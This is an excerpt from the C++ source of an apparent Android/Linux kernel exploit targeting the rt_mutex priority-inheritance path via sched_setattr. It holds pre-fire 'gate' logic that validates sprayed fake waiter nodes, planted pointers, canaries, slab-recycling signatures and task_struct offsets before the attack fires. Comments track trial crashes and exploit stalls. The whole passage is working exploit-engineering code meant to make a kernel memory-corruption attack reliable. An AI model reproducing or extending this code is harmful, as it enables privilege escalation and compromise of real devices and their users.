            /* [C] the waiter words: +0x38 lock, +0x08 right, +0x10 left. */
            hops++;
            std::uint64_t l38 = 0;
            if (!rd(blocked, kWLock, l38))
                return bad("plus38", blocked + kWLock, false);
            if (l38 == 0 || !chain_contained(l38, owned_lo, owned_hi))
                return bad("plus38", l38, false); /* pass8 strictness, every depth */
            hops++;
            std::uint64_t nxt = 0;
            if (!rd(blocked, kWRight, nxt))
                return bad("next", blocked + kWRight, false);
            if (nxt != 0 && !self_edge(blocked, nxt) &&
                !chain_contained(nxt, owned_lo, owned_hi))
                return bad("next", nxt, false);
            hops++;
            std::uint64_t prv = 0;
            if (!rd(blocked, kWLeft, prv))
                return bad("prev", blocked + kWLeft, false);
            if (prv != 0 && !self_edge(blocked, prv) &&
                !chain_contained(prv, owned_lo, owned_hi))
                return bad("prev", prv, false);

            /* [D] recurse: the lock reached via +0x38 is the next chain node. */
            if (self_edge(blocked, l38)) continue; /* tolerated self-edge */
            lock = l38;
            if (nvisited >= kFullChainMaxNodes)
                return bad("bound", lock, false);
            if (seen(lock))
                return bad("plus38", lock, true); /* cycle at the lock re-entry */
            visited[nvisited++] = lock;
        }
    }

    /* ---- pass10 (DIAGNOSIS22): the task-side containment seam --------------
     * Trial 76: the page side was PERFECT - DIAGNOSIS21 hops=1 verdict=ok at
     * both entries (planted owner=0 clean terminus), RTMXHDR owner=0, every
     * page pointer inside the owned extent, DIAGNOSIS20 verdict=ok - yet the
     * sched_setattr-driven walk still died inside the syscall (zero SYSPOST
     * lines in the whole log). The faulting word CANNOT have come from the
     * sprayed page: rt_mutex_adjust_pi (rtmutex.c:1130-1151) locks
     * task->pi_lock, reads task->pi_blocked_on and - when the waiter is not
     * the task's own stack waiter - dereferences waiter->lock (+0x38),
     * EXACTLY the trial-74 fault shape (LDR x9,[x8,#0x38] with a
     * slab-freelist-class garbage x8 = the pi_blocked_on VALUE). The requeue
     * branch additionally walks the WAKETASK victim's pi_waiters rbtree
     * (v510236_rtmutex_common.h:67/:73; task=ffffff802a79be80-class =
     * slide_init_task(), per the WAKETASK stamp). Those words live in
     * KERNEL-TASK memory the page-window reader cannot represent - trial 76
     * proved the page-only model incomplete.
     *
     * This layer models the task-side subject words as a SEPARATE containment
     * subject set over the SAME owned extent, with the SAME fail-closed
     * epistemology as the page gates (containment over bookkeeping/stamp
     * contract; no kernel-read primitive exists in this tree - see
     * pregate.hpp:30-40, DIAGNOSIS18 §3). SUBJECT RULES (first failure wins,
     * spec-pinned order):
     *   1. victim pi_lock      readability only (raw_spinlock_t word, not a
     *                          modeled pointer): unreadable => bad/unreadable
     *   2. victim pi_blocked_on  0 => clean terminus (rtmutex.c:1140 early
     *                          exit) | in-extent => planted waiter | else BAD
     *                          (live kernel-heap waiter = the trial-74/76
     *                          fault-carrier class)
     *   3. victim pi_wait       pi_waiters.rb_root.rb_node head: 0 => empty
     *                          tree (RB_EMPTY_ROOT, no tree ops) | in-extent
     *                          => planted node | else BAD
     *   4. churn pi_blocked_on  same rule as 2 (rt_mutex_adjust_pi on the
     *                          sched_setattr caller dereferences exactly this
     *                          word before the chain walk - trial-74 trace)
     * A subject whose IDENTITY is unavailable (identity==0) is SKIPPED -
     * nothing to verify, nothing to veto on (the churn task_struct VA has no
     * pre-fire userspace source; see DIAGNOSIS22 §3). Any read failure under
     * a WIRED reader fails closed: field=<token>, value=unreadable.
     *
     * Field offsets: passed in as data (TaskSideOffsets), filled on-device
     * from the profile-driven getters in kernel/runtime_struct_offsets.h
     * (:119-137 - pi_lock@0x9EC, pi_waiters@0xA00, pi_blocked_on@0xA18,
     * profile-authoritative, fallbacks matching the pinned android12-5.10
     * layout). Layout citation: include/linux/sched.h:1022-1033 orders
     * pi_lock(raw_spinlock_t)/pi_waiters(rb_root_cached)/pi_top_task/
     * pi_blocked_on; rb_root_cached = {rb_root{rb_node}, rb_leftmost}, so
     * the rb_root HEAD sits exactly at the pi_waiters offset (the leftmost
     * word +0x08 is NOT part of this gate - the spec pins the rb_node head
     * only). Spacing cross-check: 0x9EC(pi_lock,4B) .. 0xA00(pi_waiters) ..
     * 0xA08(leftmost) .. 0xA10(pi_top_task) .. 0xA18(pi_blocked_on) -
     * contiguous, no gap anomalies.
     *
     * DORMANCY (mirrors pregate.hpp's established pattern, :30-49/:162-213):
     * kTaskSideReaderAvailable stays false until a real kernel-content reader
     * lands; evaluate_task_side() then returns TaskSideVerdict{verified=
     * false}, the stamp prints task=unverified and NOTHING vetoes - the
     * strict-fail-closed-against-a-nonexistent-reader stall class (trials
     * 70/71/72; pregate's own warning) is deliberately not reproduced. Flip
     * the flag TOGETHER with defining read_task_word(); everything else
     * (rules, vocabulary, stamp grammar, veto wiring, host vectors) is
     * already in place and host-tested against an injected reader. */
    inline constexpr bool kTaskSideReaderAvailable = false;

    /* pass12b (DIAGNOSIS24): advisory mode - the predeposit gate STAMPS its
     * verdict (WALKGATE line) but never vetoes. Trial 77+79: the fail-closed
     * unknown-word veto blocks 100% of arms on marble (kernel always wakes a
     * real task outside the modeled window); the upstream PR#960 handshake
     * only works through a fired requeue. */
    inline constexpr bool kWalkGateAdvisory = true;

    /* struct task_struct pi-field offsets for the task-side gate (plain data;
     * the device glue fills it from the profile getters, host tests from the
     * pinned literals above). */
    struct TaskSideOffsets {
        std::uint64_t pi_lock_off = 0;       /* readability-only subject */
        std::uint64_t pi_wait_off = 0;       /* pi_waiters.rb_root.rb_node */
        std::uint64_t pi_blocked_on_off = 0; /* rt_mutex_waiter * */
    };

    /* One task-side finding: the first failing word. field tokens (spec-pinned
     * vocabulary): wake_pi_lock / wake_pi_blocked_on / wake_pi_wait /
     * churn_pi_blocked_on. unreadable=true => value carries no pointer (the
     * read itself failed); the stamp then prints value=unreadable. */
    struct TaskSideFinding {
        const char *field = nullptr;
        std::uint64_t value = 0;
        bool unreadable = false;
    };

    /* verdict: verified=false => no reader wired (dormant): the glue logs
     * task=unverified and MUST NOT veto (pregate Decision semantics).
     * verified=true => ok/fail is authoritative and feeds the fire veto. */
    struct TaskSideVerdict {
        bool verified = false;
        bool ok = true;
        TaskSideFinding fail{};
    };

    /* READER CONTRACT (when implemented): copy the 8-byte word at
     * task_va+off from LIVE kernel memory into out; return false on any read
     * failure (the rule then records value=unreadable and fails closed).
     * Declaration-only while kTaskSideReaderAvailable==false: the dormant
     * instantiation never emits a reference (template trick below, same as
     * pregate.hpp:191-213). Pin the offsets against kernel symbols
     * (pahole/DWARF of the exact release) before flipping - the profile
     * getters are the on-device authority meanwhile. */
    bool read_task_word(std::uintptr_t task_va, std::size_t off,
                        std::uint64_t &out) noexcept;

    /* Pure rule engine over an injected reader rd(task_va, field_off, out).
     * Allocation-free, syscall-free apart from the reader itself. Returns
     * verified=true; the DORMANCY decision lives in evaluate_task_side(). */
    template <typename Rd>
    inline TaskSideVerdict task_side_gate(std::uintptr_t victim_task,
                                          std::uintptr_t churn_task, Rd rd,
                                          std::uint64_t owned_lo,
                                          std::uint64_t owned_hi,
                                          TaskSideOffsets offs) noexcept {
        TaskSideVerdict v;
        v.verified = true;
        const auto contained = [](std::uint64_t val, std::uint64_t lo,
                                  std::uint64_t hi) {
            return val >= lo && val < hi;
        };
        const auto check = [&](const char *field, std::uintptr_t task,
                               std::uint64_t off) {
            if (task == 0) return true; /* identity absent: subject skipped */
            std::uint64_t val = 0;
            if (!rd(task, static_cast<std::size_t>(off), val)) {
                v.ok = false;
                v.fail = TaskSideFinding{field, 0, true};
                return false;
            }
            /* 0 = clean terminus (kernel fast-exit / empty tree); nonzero
             * in-extent = our plant; anything else = live kernel state. */
            if (val != 0 && !contained(val, owned_lo, owned_hi)) {
                v.ok = false;
                v.fail = TaskSideFinding{field, val, false};
                return false;
            }
            return true;
        };
        /* spec-pinned order; the pi_lock subject is readability-only (its
         * word is a spinlock state, not a modeled pointer). A subject whose
         * identity is 0 is skipped inside check() (no source => nothing to
         * verify, nothing to veto on). */
        if (!check("wake_pi_lock", victim_task, offs.pi_lock_off)) return v;
        if (!check("wake_pi_blocked_on", victim_task,
                   offs.pi_blocked_on_off))
            return v;
        if (!check("wake_pi_wait", victim_task, offs.pi_wait_off)) return v;
        if (!check("churn_pi_blocked_on", churn_task,
                   offs.pi_blocked_on_off))
            return v;
        return v;
    }

    namespace detail {
        /* Template so the dormant instantiation never emits a reference to
         * read_task_word (pregate.hpp:191-213 pattern, verbatim rationale). */
        template <bool Reader>
        [[nodiscard]] inline TaskSideVerdict evaluate_task_side_impl(
                std::uintptr_t victim_task, std::uintptr_t churn_task,
                std::uint64_t owned_lo, std::uint64_t owned_hi,
                TaskSideOffsets offs) noexcept {
            if constexpr (Reader) {
                return task_side_gate(victim_task, churn_task, &read_task_word,
                                      owned_lo, owned_hi, offs);
            } else {
                return TaskSideVerdict{}; /* verified=false: dormant */
            }
        }
    } // namespace detail

    /* Device-facing entry: honors kTaskSideReaderAvailable. Dormant =>
     * verified=false (stamp task=unverified, never vetoes). */
    [[nodiscard]] inline TaskSideVerdict evaluate_task_side(
            std::uintptr_t victim_task, std::uintptr_t churn_task,
            std::uint64_t owned_lo, std::uint64_t owned_hi,
            TaskSideOffsets offs) noexcept {
        return detail::evaluate_task_side_impl<kTaskSideReaderAvailable>(
                victim_task, churn_task, owned_lo, owned_hi, offs);
    }

    /* The DIAGNOSIS21 stamp line (allocation-free snprintf; the SAME formatter
     * feeds both fire sites and the host vectors):
     *   ok:  DIAGNOSIS21 entry=<name> hops=<n> verdict=ok
     *   bad: DIAGNOSIS21 entry=<name> hops=<n> verdict=bad link=<n>|cycle
     *        field=<token> value=<ptr> expected=[<lo>,<hi>)
     * Cycle findings print the link=cycle token in place of the hop number.
     * pass10 (DIAGNOSIS22): tsv!=nullptr appends the task-side token
     * (spec grammar, additive - the page-side fields stay verbatim):
     *   task=unverified            dormant reader (verified=false)
     *   task=ok                    all task-side words satisfied
     *   task=bad field=<tok> value=<ptr>|unreadable   first failing word */
    inline std::size_t full_chain_stamp_line(char *buf, std::size_t cap,
            const char *entry_name, const FullChainVerdict &v,
            std::uint64_t owned_lo, std::uint64_t owned_hi,
            const TaskSideVerdict *tsv = nullptr) noexcept {
        int n;
        if (v.ok) {
            n = snprintf(buf, cap, "DIAGNOSIS21 entry=%s hops=%zu verdict=ok",
                         entry_name, v.hops);
        } else {
            char linktok[24];
            if (v.fail.cycle)
                std::snprintf(linktok, sizeof(linktok), "cycle");
            else
                std::snprintf(linktok, sizeof(linktok), "%zu", v.fail.link);
            n = snprintf(buf, cap,
                         "DIAGNOSIS21 entry=%s hops=%zu verdict=bad link=%s "
                         "field=%s value=%016llx expected=[%016llx,%016llx)",
                         entry_name, v.hops, linktok,
                         v.fail.field ? v.fail.field : "?",
                         (unsigned long long) v.fail.value,
                         (unsigned long long) owned_lo,
                         (unsigned long long) owned_hi);
        }
        if (n > 0 && tsv != nullptr &&
            static_cast<std::size_t>(n) < cap) {
            int m;
            if (!tsv->verified) {
                m = snprintf(buf + n, cap - static_cast<std::size_t>(n),
                             " task=unverified");
            } else if (tsv->ok) {
                m = snprintf(buf + n, cap - static_cast<std::size_t>(n),
                             " task=ok");
            } else {
                char valtok[24];
                if (tsv->fail.unreadable)
                    std::snprintf(valtok, sizeof(valtok), "unreadable");
                else
                    std::snprintf(valtok, sizeof(valtok), "%016llx",
                                  (unsigned long long) tsv->fail.value);
                m = snprintf(buf + n, cap - static_cast<std::size_t>(n),
                             " task=bad field=%s value=%s",
                             tsv->fail.field ? tsv->fail.field : "?", valtok);
            }
            n = (m > 0) ? n + m : n;
        }
        return n > 0 ? static_cast<std::size_t>(n) : 0;
    }

    /* ---- Part 3: on-device pre-fire gate ---------------------------------
     * A compact, allocation-free wrapper that runs the SAME replay() over the
     * ACTUAL bytes the walk will read (the deposit words + planted pointers),
     * inside the consumer's zero-syscall critical section. Returns the verdict;
     * the caller ABORTS the sched_setattr fire when !safe. The reconstruction
     * is a bounded set of known offsets - no syscalls, no heap on the verdict
     * path (only caller-owned byte buffers are referenced). */
    struct GateIn {
        std::uint64_t task_va;          /* the sched_setattr trigger target */
        std::uint64_t stack_waiter_va;  /* the deposited stack waiter */
        std::uint64_t lock_va;          /* the armed lock slot */
        std::uint64_t node_va;          /* the armed sentinel node */
        std::uint64_t in0_va;           /* the W1 relink value node (page+0x100) */
        std::uint64_t img_base, img_end;
        /* actual lock-header words (from the deposit/re-read) */
        std::uint64_t lock_wait_lock, lock_root, lock_leftmost, lock_owner;
        /* actual sentinel-node words */
        std::uint64_t node_pc, node_right, node_left, node_task, node_lock,
            node_prio;
        /* actual stack-waiter (deposit) words */
        std::uint64_t sw_pc, sw_right, sw_left, sw_task, sw_lock, sw_prio;
        std::int32_t task_prio;
        /* pass8 (DIAGNOSIS20): the owned spray extent [lo, hi) that the walked
         * node's +0x38 (lock) target must land in. Both device gates inject it
         * from heap.current.base + attack::kPayloadChunkSize; an unset/empty
         * extent fails closed (plus38_readability). */
        std::uint64_t owned_lo, owned_hi;
    };

    inline Verdict walk_gate(const GateIn &in) {
        std::uint8_t lockb[0x20], nodeb[0x50], swb[0x50], in0b[0x20], rtb[0xB00],
            imgb[16];
        std::memset(lockb, 0, sizeof(lockb));
        std::memset(nodeb, 0, sizeof(nodeb));
        std::memset(swb, 0, sizeof(swb));
        std::memset(in0b, 0, sizeof(in0b));
        std::memset(rtb, 0, sizeof(rtb));
        std::memset(imgb, 0, sizeof(imgb));
        auto st64 = [](std::uint8_t *b, std::size_t off, std::uint64_t v) {
            std::memcpy(b + off, &v, 8);
        };
        st64(lockb, kLockWaitLock, in.lock_wait_lock);
        st64(lockb, kLockRoot, in.lock_root);
        st64(lockb, kLockLeftmost, in.lock_leftmost);
        st64(lockb, kLockOwner, in.lock_owner);
        st64(nodeb, kWParentColor, in.node_pc);
        st64(nodeb, kWRight, in.node_right);
        st64(nodeb, kWLeft, in.node_left);
        st64(nodeb, 0x18, in.node_va + 0x18);
        st64(nodeb, kWTask, in.node_task);
        st64(nodeb, kWLock, in.node_lock);
        st64(nodeb, kWPrio, in.node_prio);
        st64(nodeb, kWDeadline, 0);
        st64(swb, kWParentColor, in.sw_pc);
        st64(swb, kWRight, in.sw_right);
        st64(swb, kWLeft, in.sw_left);
        st64(swb, 0x18, in.stack_waiter_va + 0x18);
        st64(swb, kWTask, in.sw_task);
        st64(swb, kWLock, in.sw_lock);
        st64(swb, kWPrio, in.sw_prio);
        st64(swb, kWDeadline, 0);
        st64(rtb, kTPiBlockedOn, in.stack_waiter_va);
        st64(rtb, kTPrio, static_cast<std::uint64_t>(in.task_prio));
        st64(rtb, kTDlDeadline, 0);
        st64(rtb, kTPiLock, 0);

        Mem m;
        m.record = false; /* no step buffer: zero-syscall, zero-alloc verdict */
        m.add_region(in.lock_va, in.lock_va + 0x20, Klass::Bytes, lockb,
                     sizeof(lockb));
        m.add_region(in.node_va, in.node_va + 0x50, Klass::Bytes, nodeb,
                     sizeof(nodeb));
        m.add_region(in.stack_waiter_va, in.stack_waiter_va + 0x50,
                     Klass::Bytes, swb, sizeof(swb));
        m.add_region(in.in0_va, in.in0_va + 0x20, Klass::Bytes, in0b,
                     sizeof(in0b));
        m.add_region(in.task_va, in.task_va + 0xB00, Klass::RealTask, rtb,
                     sizeof(rtb));
        m.add_region(in.img_base, in.img_end, Klass::Image, imgb, sizeof(imgb));
        Verdict rv = replay(m, in.task_va, in.task_va);
        /* pass7.4 (DIAGNOSIS19 §5): upgrade a CLEAN walk whose header root
         * does not point at the stamped node - the mismatch class the
         * load-only model cannot see (a foreign-but-readable root replays
         * SAFE while the kernel's [663]/[684] tree operations descend through
         * bytes that are NOT our plant). Fires only when the replay itself is
         * safe: an unsafe replay already carries its own (more specific)
         * finding, e.g. the enqueue-descent load failure. Main phase => the
         * predeposit veto rule stands it on ANY prio word. */
        if (rv.safe) {
            const RequeueCoherence rc =
                    requeue_coherence(in.lock_root, in.node_va);
            if (!rc.coherent) {
                rv.safe = false;
                rv.field = "lock->waiters.rb_node";
                rv.src = "rtmutex.c:684";
                rv.why = rc.why;
                rv.phase = WalkPhase::Main;
                rv.va = in.lock_root;
                rv.val = in.node_va; /* the expected stamp */
            }
        }
        /* pass8 (DIAGNOSIS20): upgrade a CLEAN walk whose planted node's +0x38
         * (lock) word no longer resolves inside the owned spray extent - the
         * trial-74 fault class (LDR x9,[x8,#0x38] on a dangling/planted base).
         * The load-only replay cannot see it either: with rb_leftmost=0 the
         * top_waiter BUG_ON(w->lock==lock) load never runs in the model, and
         * the chain waiter's own ->lock comes from the modeled stack words -
         * so a foreign +0x38 target replays SAFE while the kernel follows it.
         * Same additive rule as the coherence guard above: fires only on a
         * still-safe walk (an unsafe replay keeps its more specific finding);
         * Main phase => the predeposit veto stands it on ANY prio word. */
        if (rv.safe) {
            const Plus38Readability p38 =
                    plus38_readability(in.node_lock, in.owned_lo,
                                       in.owned_hi);
            if (!p38.ok) {
                rv.safe = false;
                rv.field = "owner+0x38";
                rv.src = "prewalk";
                rv.why = p38.why;
                rv.phase = WalkPhase::Main;
                rv.va = in.node_va + kWLock; /* the +0x38 word's address */
                rv.val = in.node_lock;       /* the target it names */
            }
        }
        return rv;
    }

    /* ---- pass7.1 (DIAGNOSIS16): the pre-deposit prio-word rule -----------
     * The PRE-requeue gate (PiRace::run, threads.cpp) runs BEFORE the deposit
     * stashes the armed slot node, so its identity falls back to the legacy W0
     * waiter. The spray builder stamps that node's +0x40 prio word
     * deterministically with kernel::FAKE_WAITER_PRIO (140; support/util.cpp
     * put32 at W0_OFF + the profile prio offset / FAKE_WAITER_PI_TREE_PRIO_OFF,
     * upper half zero in the zero-initialized buffer), while the DEPOSITED
     * slot node carries memory::kRtMutexSentinelPrio (0xFFFFFFFF). Both words
     * prove the page still carries OUR plant -> not hot -> proceed. Any OTHER
     * word can only come from a live kernel node (the S9 class; gl68/gl69 saw
     * varying prios such as 200) -> veto, fail closed. Trial 70 proved the raw
     * sentinel-equality clause vetoes EVERY arm on the constant template 0x8c
     * (14/14 distinct pages, 0 requeues) and stalls the exploit.
     *
     * kPredepositTemplatePrio is a LOCAL copy of kernel::FAKE_WAITER_PRIO:
     * kernel/constants.hpp pulls kernel/offset.h, which requires TARGET_CONFIG_H
     * that hermetic host TUs (walk_replay_test, no Makefile change) do not
     * define. threads.cpp static_asserts the agreement with the real kernel
     * constant, so any divergence fails the build (two-sided consistency). */
    inline constexpr std::uint64_t kPredepositTemplatePrio = 140;

    [[nodiscard]] inline bool predeposit_prio_baseline(
            std::uint64_t word) noexcept {
        return word == static_cast<std::uint64_t>(memory::kRtMutexSentinelPrio) ||
               word == kPredepositTemplatePrio;
    }

    /* One pre-deposit gate decision: true => VETO the arm. A non-baseline word
     * vetoes outright (hot node - keeps the S9-class power, including low-prio
     * hot nodes the enqueue sort alone would place right of the trigger). On a
     * baseline word the replay's WAKE CONTINUATION is downgraded as a WHOLE
     * PATH: every finding tagged WalkPhase::WakeContinuation - exactly the
     * fields recorded inside wake_up_process(), i.e. {wake_task->state,
     * wake_task->pi_lock, wake_task->sched_class, sched_class->enqueue_task}
     * with a NAMED why (image-indexed/user) - proceeds (pass11: an UNNAMED
     * word vetoes instead; see the fail-closed UNNAMED-word rule above).
     * Rationale:
     * the deterministic template stamp (140) vs the device trigger prio (120 +
     * PSELECT_CONSUMER_NICE = 139) sorts the requeued waiter LEFT of the
     * template node, rb_leftmost moves onto the LIVE stack waiter and the
     * rtmutex.c:703-704 wake fires on it; dereferencing the template's own
     * task/lock pointers through that wake is a modeling artifact, NOT evidence
     * of a hot slot - on the live trigger task the same wake is the ordinary
     * PI propagation wake, and the S9 dangling/fake-pointer deref class needs
     * a HOT node arming leftmost. Trial 71 proved a single-signature whitelist
     * (pass7.1: only sched_class->enqueue_task/image-indexed, the HOST-modeled
     * shape where fill_gate parks the wake target inside the wide image window)
     * misses the DEVICE shape: the template carries REAL kernel-range task
     * pointers, so the wake walk dies at a LOAD - field=wake_task->pi_lock -
     * and vetoed 12/12 arms (stall). pass11 (DIAGNOSIS23) refines the closure
     * rule BY WHY: the downgrade survives for NAMED findings (the recognized
     * shapes above), but an UNNAMED word (why=unknown/null/unrecognized) STANDS
     * and vetoes even on a baseline word - trial 76's fired attempt passed
     * through exactly that hole and died inside the syscall. Findings OUTSIDE
     * the wake path (entry->prio, lock/tree/task provenance, top_waiter->task,
     * ...) stand and veto with their own field on ANY prio word. */
    /* ---- pass11 (DIAGNOSIS23): the fail-closed UNNAMED-word rule ----------
     * Trial 76 (pass-9-era log lines): every armed attempt stamped
     * "WALKGATE ... verdict=SAFE field=wake_task->pi_lock why=unknown
     * src=predeposit node_prio=...8c" and the LAST one FIRED - then died
     * inside the sched_setattr walk (zero SYSPOST lines). why=unknown is the
     * model failing to NAME what it loaded: the device slide_init_task() page
     * offset (0xE80 in trial 76) pushes the +0x9EC pi_lock load past the
     * single-page image window, the VA matches no region, and the replay
     * records an unclassifiable failure. The pass7.2 downgrade let it through
     * ("could not verify, merely did not fail"); the pass-11 directive is
     * absolute: NEVER proceed on a word the gate cannot name.
     *
     * NAMED vs UNNAMED: the replay attaches provenance names to every finding
     * it CAN classify - "image-indexed" (second-level deref of an image value)
     * and "user" (user-range VA). Those are the RECOGNIZED shapes: on a
     * baseline prio word they keep the pass7.2 wake-closure downgrade and
     * PROCEED (the trials-70/71/72 stall-safety contract: the host-modeled
     * plant shape must keep firing). Anything else - "unknown", null, or any
     * future token outside the named set - is UNNAMED: the arm is VETOed with
     * the same skip mechanic as UNSAFE (ROUTE_RETRYABLE step 22, deposit
     * unconsumed, backend retry re-sprays; skips are free).
     *
     * Stamp grammar (threads.cpp glue): the unknown-veto prints
     *   WALKGATE arm_id=<n> verdict=VETO field=<same field>
     *        why=unknown-<word:016x> src=predeposit ...
     * where <word> is the unrecognized word the model observed: the stored
     * VALUE when the failure captured one (store-miss findings carry the
     * word being stored), otherwise the unclassifiable ADDRESS the load
     * targeted (load misses never read a value: val==0 by construction). The
     * address is the garbage pointer's page - the next trial prints exactly
     * what the kernel would later fault around. */
    [[nodiscard]] inline bool walk_finding_named(const char *why) noexcept {
        return why != nullptr &&
               (std::strcmp(why, "image-indexed") == 0 ||
                std::strcmp(why, "user") == 0);
    }

    /* True when gv is the pass-11 unknown-word case: baseline prio word +
     * WakeContinuation-phase finding + UNNAMED why. The veto itself is baked
     * into predeposit_prio_veto(); the glue ORs this predicate only to pick
     * the stamp form (verdict=VETO + why=unknown-<word>). */
    [[nodiscard]] inline bool predeposit_unknown_veto(const Verdict &gv,
            std::uint64_t node_prio) noexcept {
        if (!predeposit_prio_baseline(node_prio)) return false; /* hot: separate case */
        if (gv.safe) return false;                              /* clean plant */
        if (gv.phase != WalkPhase::WakeContinuation) return false;
        return !walk_finding_named(gv.why);
    }

    /* The word stamped as why=unknown-<word:016x>: the observed value when the
     * model captured one (store-miss findings carry the stored word), else the
     * unclassifiable load address (load-miss findings record val=0). */
    [[nodiscard]] inline std::uint64_t unknown_stamp_word(
            const Verdict &gv) noexcept {
        return gv.val != 0 ? gv.val : gv.va;
    }

    [[nodiscard]] inline bool predeposit_prio_veto(const Verdict &gv,
                                                   std::uint64_t node_prio) noexcept {
        if (!predeposit_prio_baseline(node_prio)) return true; /* hot */
        if (gv.safe) return false;                             /* clean plant */
        if (gv.phase != WalkPhase::WakeContinuation) return true; /* non-wake stands */
        /* pass11: the wake closure downgrades ONLY named findings; an unnamed
         * (unknown/null/unrecognized) word fails closed. */
        return !walk_finding_named(gv.why);
    }

    /* ---- pass13 (PREWALK-CANARY): the fail-closed pre-walk neighborhood
     * gate ------------------------------------------------------------
     * night-2 invited the sched_setattr walk onto a landing ~99 MB past
     * img_end (page ffffff803e258000; DIAGNOSIS20/21 verdict=ok, then the
     * trace died mid-walk) and night-1 burned four zerocheck rejects whose
     * mismatched words were recycled-slab size fields (0x2040/0x2080/
     * 0x20c0/0x2100) with no classification token on the abort. Every
     * existing page-side gate inspects words INSIDE the owned window only;
     * nothing named the landing REGION or the slot/neighborhood residue
     * class before the invite. This layer adds exactly three classes, checked
     * in spec-pinned order (first failure wins):
     *   1. wrong_region    - pure VA arithmetic over the detected image span
     *                        and the direct-map bound: the sprayed chunk must
     *                        land ABOVE img_end + kCanaryMinImageGap and
     *                        BELOW g_direct_map_end (winner family sits
     *                        ~32 GiB above img_end; both observed-bad pages
     *                        sit <=0.74 GiB above it - the 8 GiB threshold
     *                        separates the classes with >4x/<10x margins).
     *   2. slot_recycled   - the armed slot's 0x40-byte window (both chunk
     *                        copies) must equal the rebuilt plant expectation
     *                        {0, node_va, 0, 0, canary x4}; any word matching
     *                        the night-1 recycled signature (even value in
     *                        [0x2000, 0x2200]) names why=recycled-signature.
     *   3. foreign_neighbor - the edge bands of BOTH chunk copies
     *                        (chunk-local [0x000,0x100) and [0x7F00,0x8000),
     *                        128 words, all outside the DIAGNOSIS11 §2.4
     *                        stamp exclusions) must still carry our planted
     *                        canaries: anything else is foreign content in
     *                        the readable half around the owned window.
     * Epistemology (same contract as DIAGNOSIS20/21 / DIAGNOSIS11 §2.4): with
     * no kernel-read primitive (kTaskSideReaderAvailable stays false),
     * "readable" means equality over the LOCAL plant image at gate time; the
     * kernel-side neighborhood beyond the owned window is a documented blind
     * spot, not papered over. Class 1 needs no readback at all.
     * Allocation-free and syscall-free like the rest of this header: fixed
     * scalars in, POD verdict out, snprintf-only stamp formatters. The glue
     * (route/select_stack_route.cpp) supplies session/profile/kernel values;
     * it runs OUTSIDE the consumer critical section, but the engine itself
     * could move into one without change. */

    enum class CanaryReason : int32_t {
        WrongRegion = 0,
        SlotRecycled = 1,
        ForeignNeighbor = 2,
    };

    /* Minimum acceptable gap between img_end and the landing (8 GiB): >10x
     * above the worst observed suspect (0.74 GiB), >4x below the best
     * observed good landing (~32.3 GiB). */
    inline constexpr std::uint64_t kCanaryMinImageGap = 0x2ULL << 32;

    /* night-1 recycled signature: even slab size/freelist residue values
     * where the plant expects zeros/pointers. Inclusive bounds per the plan;
     * legitimate plant words are 0, >= 0xffffff80... or 0xCA66..., so no
     * collision is possible. */
    inline constexpr std::uint64_t kCanaryRecycledWordLo = 0x2000ULL;
    inline constexpr std::uint64_t kCanaryRecycledWordHi = 0x2200ULL;

    /* Neighborhood sample bands (chunk-local buffer offsets). Both sit clear
     * of every DIAGNOSIS11 §2.4 exclusion ([0x100,0x118) ... [0x6800,0x6900))
     * and of the slot/node areas under either landing delta, so their expected
     * content is pure canary by construction (prewalk_canary_test pins this
     * against the real builder output). */
    inline constexpr std::size_t kCanaryBandHeadLo = 0x0000;
    inline constexpr std::size_t kCanaryBandHeadHi = 0x0100;
    inline constexpr std::size_t kCanaryBandTailLo = 0x7F00;
    inline constexpr std::size_t kCanaryBandTailHi = 0x8000;

    [[nodiscard]] inline constexpr const char *canary_reason_token(
            CanaryReason reason) noexcept {
        switch (reason) {
            case CanaryReason::WrongRegion:
                return "wrong_region";
            case CanaryReason::SlotRecycled:
                return "slot_recycled";
            case CanaryReason::ForeignNeighbor:
                return "foreign_neighbor";
        }
        return "wrong_region"; /* unreachable: every enumerator covered */
    }

    /* All canary inputs the route glue can supply at gate time (pure values +
     * the local plant image pointer; nothing is owned or borrowed across the
     * call). landed == heap.current.base; img_* == detected_image_span();
     * direct_map_end == kernel::g_direct_map_end; plant_buf/len ==
     * heap.skb_buffer + its allocation size; payload_delta == the active
     * plant delta (fake_w0 - base - W0_OFF); slot_* describe the armed lock
     * slot (attack::slot_geometry) and are ignored when !slot_armed
     * (guard/spray mode has no armed slot). */
    struct CanaryIn final {
        std::uintptr_t landed = 0;
        std::uintptr_t img_base = 0;
        std::uintptr_t img_end = 0;
        std::uintptr_t direct_map_end = 0;
        const unsigned char *plant_buf = nullptr;
        std::size_t plant_len = 0;
        long long payload_delta = 0;
        bool slot_armed = false;
        std::uintptr_t page_base = 0;
        std::uintptr_t slot_va = 0;
        std::uintptr_t slot_node_va = 0;
    };

    struct CanaryVerdict final {
        bool ok = false;
        CanaryReason reason = CanaryReason::WrongRegion;
        const char *why = "";      /* auxiliary detail token; "" when ok */
        std::size_t off = 0;       /* buffer-global offset of the bad word
                                    * (word classes); SIZE_MAX when the
                                    * window is unrepresentable */
        std::uint64_t want = 0;    /* expected word (word classes; 0 for
                                    * region classes - the detail line
                                    * carries the landmarks instead) */
        std::uint64_t got = 0;     /* observed word / landing VA */
    };

    /* True for the night-1 recycled signature: an EVEN value in
     * [kCanaryRecycledWordLo, kCanaryRecycledWordHi]. Odd values and
     * out-of-range words are excluded to avoid false positives. */
    [[nodiscard]] inline bool canary_word_recycled(std::uint64_t word) noexcept {
        return (word & 1ULL) == 0ULL && word >= kCanaryRecycledWordLo &&
               word <= kCanaryRecycledWordHi;
    }

    /* Native-endian 8-byte load (memcpy; same convention as the planter's
     * span_store64 and the consumer's buffer reader - LE targets only). */
    [[nodiscard]] inline std::uint64_t canary_load_word(const unsigned char *base,
            std::size_t off) noexcept {
        std::uint64_t v = 0;
        std::memcpy(&v, base + off, sizeof(v));
        return v;
    }

    /* Expected canary word at one chunk-local buffer offset under the active
     * delta - the SAME mapping fill_plant_canaries used when planting
     * (plant_page_off: (buf_off + delta) & kRtMutexChunkMask). */
    [[nodiscard]] inline std::uint64_t canary_expect_word(
            std::size_t buf_off, long long payload_delta) noexcept {
        const std::uintptr_t page_off = static_cast<std::uintptr_t>(
                (static_cast<long long>(buf_off) + payload_delta) &
                static_cast<long long>(memory::kRtMutexChunkMask));
        return memory::rt_mutex_canary(page_off);
    }

    /* The three checks, first failure wins. Returns the verdict; never
     * touches anything outside CanaryIn. Fail-closed on every path that
     * cannot produce a positive identification (missing buffer,
     * unrepresentable window, degenerate span). */
